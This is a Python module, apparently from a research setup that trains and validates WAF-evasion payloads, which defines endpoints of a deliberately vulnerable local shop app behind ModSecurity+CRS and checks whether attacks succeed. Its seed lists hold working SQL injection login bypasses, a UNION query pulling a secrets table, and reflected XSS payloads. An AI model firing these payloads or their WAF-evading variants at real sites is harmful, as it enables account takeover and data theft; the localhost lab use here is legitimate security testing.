"""
Real exploitation targets: the live VulnShop endpoints behind real ModSecurity+CRS.

Shared by the real-app TRAINING env (real_env.py) and the validation script. A payload
"succeeds" only if it (1) is not blocked by CRS (status != 403) AND (2) actually exploits
the app (the FLAG comes back, or a live XSS is reflected). The app itself is the oracle.
"""

from __future__ import annotations

import re

import requests

WAF_URL = "http://localhost:8090"      # ModSecurity+CRS in front of VulnShop
DIRECT_URL = "http://localhost:8091"   # VulnShop directly (no WAF) — vulnerability baseline

_LIVE_XSS = re.compile(r"<\s*script|\bon[a-z]{3,}\s*=|javascript:", re.IGNORECASE)


def _sqli_auth(body: str, _payload: str) -> bool:
    return "FLAG{auth_bypassed" in body


def _sqli_exfil(body: str, _payload: str) -> bool:
    return "FLAG{secret_exfiltrated" in body


def _reflected_xss(body: str, payload: str) -> bool:
    # the app reflects exactly what it received; a live XSS payload appears raw in the body
    return payload in body and bool(_LIVE_XSS.search(payload))


# Seeds include comment-style auth bypass (admin'--), which is the kind that survives CRS.
ENDPOINTS = [
    {
        "name": "login (auth bypass)", "path": "/login", "param": "username",
        "extra": {"password": "x"}, "attack": "sqli", "success": _sqli_auth,
        # comment-style auth bypasses (work in SQLite) + an OR-based one CRS will catch
        "seeds": ["admin'-- ", "admin' -- ", "admin'/**/-- ",
                  "admin'-- -", "' OR '1'='1' -- "],
    },
    {
        "name": "product (UNION exfil)", "path": "/product", "param": "id",
        "extra": {}, "attack": "sqli", "success": _sqli_exfil,
        "seeds": ["0 UNION SELECT secret, idx FROM secrets -- ",
                  "1 OR 1=1 UNION SELECT secret, idx FROM secrets -- "],
    },
    {
        "name": "search (reflected XSS)", "path": "/search", "param": "q",
        "extra": {}, "attack": "xss", "success": _reflected_xss,
        "seeds": ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>",
                  "<svg onload=alert(1)>", "<body onload=alert(1)>"],
    },
]


def send(base: str, endpoint: dict, payload: str, timeout: float = 5.0):
    """Send one payload to an endpoint. Returns (status_code, body). -1 on network error."""
    params = {endpoint["param"]: payload, **endpoint["extra"]}
    try:
        r = requests.get(base + endpoint["path"], params=params, timeout=timeout)
        return r.status_code, r.text
    except requests.RequestException:
        return -1, ""
